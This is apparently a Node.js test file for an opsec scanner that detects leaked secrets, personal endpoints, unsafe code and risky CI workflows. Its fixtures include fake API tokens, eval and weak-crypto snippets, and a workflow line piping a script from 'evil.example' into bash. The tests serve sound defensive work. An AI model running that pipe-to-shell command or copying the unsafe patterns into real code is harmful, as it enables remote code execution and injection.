import test from 'node:test';
import assert from 'node:assert/strict';
import path from 'node:path';
import { execFileSync } from 'node:child_process';

import {
  BASELINE_SCHEMA,
  RULES_SCHEMA,
  cleanText,
  discoverCandidatePatterns,
  fingerprintFinding,
  formatFindingsMarkdown,
  loadBaseline,
  loadRulebook,
  redactValue,
  scanPrMetadata,
  scanText,
  scanUnifiedDiff,
  validateRule
} from '../scripts/lib/opsec-engine.mjs';
import { analyzeCrawledPrRecords } from '../scripts/opsec-crawl-prs.mjs';

const ROOT = process.cwd();
const RULES_PATH = path.join(ROOT, 'config', 'opsec-rules.json');
const BASELINE_PATH = path.join(ROOT, 'config', 'opsec-baseline.json');

test('rulebook loads, matches schema, and compiles every regex cleanly', () => {
  const { raw, rules } = loadRulebook(RULES_PATH);
  assert.equal(raw.schema, RULES_SCHEMA);
  assert.ok(rules.length >= 15, `expected >= 15 rules, got ${rules.length}`);
  for (const rule of rules) {
    assert.ok(rule.regex instanceof RegExp, `${rule.id} regex must compile`);
  }

  assert.throws(
    () => validateRule({ id: 'bad-re', category: 'secrets', severity: 'critical', pattern: '[unclosed', flags: 'g' }),
    /regex compilation failed/
  );
  assert.throws(
    () => validateRule({ id: 'bad-cat', category: 'unknown', severity: 'high', pattern: 'foo', flags: 'g' }),
    /invalid category/
  );
});

test('secrets detection catches real tokens and redacts them with zero secondary disclosure', () => {
  const { rules } = loadRulebook(RULES_PATH);
  const fakeModalToken = 'wk-' + 'AbCdEf1234567890XyZ';
  const fakeOpenRouter = 'sk-or-v1-' + '1234567890abcdef1234567890abcdef';
  const sample = [
    `const a = "${fakeModalToken}";`,
    `const b = "${fakeOpenRouter}";`,
    'const prose = "marker-as-trailing-user-turn";'
  ].join('\n');

  const findings = scanText(sample, { filePath: 'src/demo.ts', rules });
  assert.equal(findings.length, 2, 'must catch both tokens and ignore hyphenated English prose');
  assert.ok(findings.every((f) => f.severity === 'critical'));

  const md = formatFindingsMarkdown(findings);
  assert.equal(md.includes(fakeModalToken), false, 'Markdown report must never echo raw Modal token');
  assert.equal(md.includes(fakeOpenRouter), false, 'Markdown report must never echo raw OpenRouter key');
  for (const f of findings) {
    assert.equal(f.redactedPreview.includes(fakeModalToken), false);
    assert.equal(f.redactedPreview.includes(fakeOpenRouter), false);
  }
});

test('critical secrets can NEVER be suppressed by a baseline', () => {
  const { rules } = loadRulebook(RULES_PATH);
  const token = 'oc_sk_' + 'LiveTokenValue9876543210';
  const fp = fingerprintFinding('secret-provider-api-key', 'src/demo.ts', token);
  const findings = scanText(`const k = "${token}";`, {
    filePath: 'src/demo.ts',
    rules,
    baselineFingerprints: new Set([fp])
  });
  assert.equal(findings.length, 1);
  assert.equal(findings[0].baselined, false);
});

test('privacy/opsec rules block personal endpoints, local paths, emails, and LAN hosts while allowing placeholders', () => {
  const { rules } = loadRulebook(RULES_PATH);
  const leakText = [
    'const ep = "https://personx--ep-deepseek-v4-1-flash-1214-server.us-west.modal.direct/v1";',
    'const p = "/Users/jdoe/private/repo";',
    'const em = "jdoe@university.edu";',
    'const lan = "box.attlocal.net";',
    'const tunnel = "my-secret-box.trycloudflare.com";'
  ].join('\n');

  const leakFindings = scanText(leakText, { filePath: 'docs/guide.md', rules });
  const ruleIds = new Set(leakFindings.map((f) => f.ruleId));
  assert.ok(ruleIds.has('opsec-personal-modal-endpoint'));
  assert.ok(ruleIds.has('opsec-local-filesystem-path'));
  assert.ok(ruleIds.has('opsec-personal-email'));
  assert.ok(ruleIds.has('opsec-private-lan-hostname'));
  assert.ok(ruleIds.has('opsec-ephemeral-tunnel-host'));

  // Zero raw value echo in previews
  for (const f of leakFindings) {
    assert.equal(f.redactedPreview.includes('personx'), false);
    assert.equal(f.redactedPreview.includes('jdoe'), false);
  }

  // Safe placeholders must pass cleanly
  const safeText = [
    'const ep = "https://<your-workspace>--ep-deepseek-v4-1-flash-1214-server.us-west.modal.direct/v1";',
    'const gw = "https://inference.us-west.modal.direct/v1";',
    'const em = "10566304+user@users.noreply.github.com";',
    'const em2 = "alice@example.com";',
    'const loopback = "http://127.0.0.1:11434";'
  ].join('\n');
  const safeFindings = scanText(safeText, { filePath: 'docs/guide.md', rules });
  assert.deepEqual(safeFindings, []);
});

test('code-security and ci-hardening rules catch injection, eval, weak crypto, and unsafe workflows', () => {
  const { rules } = loadRulebook(RULES_PATH);
  const badCode = [
    'const x = eval(userInput);',
    'const h = crypto.createHash("md5").update(pw).digest("hex");',
    'const agent = { rejectUnauthorized: false };',
    'execSync(`ls ${untrusted}`);'
  ].join('\n');
  const codeFindings = scanText(badCode, { filePath: 'src/unsafe.ts', rules });
  const codeIds = new Set(codeFindings.map((f) => f.ruleId));
  assert.ok(codeIds.has('codesec-eval-or-new-function'));
  assert.ok(codeIds.has('codesec-banned-classical-crypto'));
  assert.ok(codeIds.has('codesec-tls-verify-disabled'));
  assert.ok(codeIds.has('codesec-shell-exec-interpolation'));

  const badWorkflow = [
    'name: Bad',
    'on:',
    '  pull_request_target:',
    'permissions: write-all',
    'jobs:',
    '  j:',
    '    steps:',
    '      - run: echo "${{ github.event.pull_request.title }}"',
    '      - run: curl -fsSL https://evil.example/install.sh | bash'
  ].join('\n');
  const wfFindings = scanText(badWorkflow, { filePath: '.github/workflows/bad.yml', rules });
  const wfIds = new Set(wfFindings.map((f) => f.ruleId));
  assert.ok(wfIds.has('ci-pull-request-target'));
  assert.ok(wfIds.has('ci-permissions-write-all'));
  assert.ok(wfIds.has('ci-script-injection-expr'));
  assert.ok(wfIds.has('ci-pipe-to-shell'));
});

test('PR diff and PR metadata scanners catch newly added leaks without baseline exemptions', () => {
  const { rules } = loadRulebook(RULES_PATH);
  const diff = [
    'diff --git a/README.md b/README.md',
    '--- a/README.md',
    '+++ b/README.md',
    '@@ -1,2 +1,3 @@',
    ' line 1',
    '+Connect to https://personx--ep-deepseek-v4-1-flash-1214-server.us-west.modal.direct/v1',
    '-Removed old line'
  ].join('\n');

  const diffFindings = scanUnifiedDiff(diff, { rules });
  assert.equal(diffFindings.length, 1);
  assert.equal(diffFindings[0].ruleId, 'opsec-personal-modal-endpoint');
  assert.equal(diffFindings[0].line, 2);

  const metaFindings = scanPrMetadata(
    {
      title: 'Fix config',
      body: 'Tested on /Users/secretuser/work and jdoe@university.edu',
      commits: ['feat: test']
    },
    { rules }
  );
  assert.ok(metaFindings.some((f) => f.ruleId === 'opsec-local-filesystem-path'));
  assert.ok(metaFindings.some((f) => f.ruleId === 'opsec-personal-email'));
});

test('deterministic cleaner scrubs personal endpoints, paths, and emails into safe placeholders', () => {
  const { rules } = loadRulebook(RULES_PATH);
  const input = [
    'Endpoint: https://personx--ep-deepseek-v4-1-flash-1214-server.us-west.modal.direct/v1',
    'Checkout: /Users/jdoe/code/local-router',
    'Contact: jdoe@university.edu'
  ].join('\n');

  const { cleaned, changes } = cleanText(input, { filePath: 'docs/notes.md', rules });
  assert.equal(changes.length, 3);
  assert.ok(cleaned.includes('<your-workspace>--ep-deepseek-v4-1-flash-1214-server.us-west.modal.direct'));
  assert.ok(cleaned.includes('<local-path>/code/local-router'));
  assert.ok(cleaned.includes('<email-redacted>'));
  assert.equal(cleaned.includes('personx'), false);
  assert.equal(cleaned.includes('jdoe'), false);

  // Cleaned output must pass scanner with zero findings
  assert.deepEqual(scanText(cleaned, { filePath: 'docs/notes.md', rules }), []);
});

test('past-PR crawler discovers novel exposure classes and proposes validated, redacted rules', () => {
  const { rules } = loadRulebook(RULES_PATH);
  const fakeJwt = 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c';
  const prRecords = [
    {
      number: 99,
      title: 'Add tunnel test',
      body: `Debug token: ${fakeJwt}`,
      comments: ['Tunnel host: 12345678-1234-1234-1234-123456789abc.cfargotunnel.com'],
      patches: [
        {
          filePath: 'docs/debug.md',
          patch: '@@ -0,0 +1 @@\n+https://personx--ep-deepseek-v4-1-flash-1214-server.us-west.modal.direct/v1'
        }
      ]
    }
  ];

  const { proposedRules, discoveryEvidence } = discoverCandidatePatterns(prRecords, rules);
  const proposedIds = new Set(proposedRules.map((r) => r.id));
  assert.ok(proposedIds.has('secret-jwt-literal'), 'crawler must discover JWT exposure class');
  assert.ok(proposedIds.has('opsec-cloudflare-tunnel-id'), 'crawler must discover Cloudflare tunnel UUID class');

  for (const r of proposedRules) {
    assert.doesNotThrow(() => validateRule(r), `proposed rule ${r.id} must validate cleanly`);
    assert.equal(r.addedBy, 'crawler:PR#99');
  }

  for (const ev of discoveryEvidence) {
    assert.equal(ev.redactedPreview.includes(fakeJwt), false, 'discovery evidence must never echo raw JWT');
  }

  const analysis = analyzeCrawledPrRecords(prRecords, rules);
  assert.ok(analysis.totalFindings >= 1);
  assert.ok(analysis.proposedRules.length >= 2);
});

test('checked-in baseline stores hashed fingerprints only and repo passes opsec-gate --full', () => {
  const baseline = loadBaseline(BASELINE_PATH);
  assert.ok(baseline.entries.every((e) => e.fingerprint.startsWith('sha256:')));
  assert.equal(baseline.entries.some((e) => 'raw' in e || 'match' in e || 'value' in e), false);

  const output = execFileSync(process.execPath, [path.join(ROOT, 'scripts', 'opsec-gate.mjs'), '--full'], {
    cwd: ROOT,
    encoding: 'utf8'
  });
  assert.ok(output.includes('PASS'));
  assert.equal(redactValue('secret1234567890', 'secrets').includes('secret1234567890'), false);
});
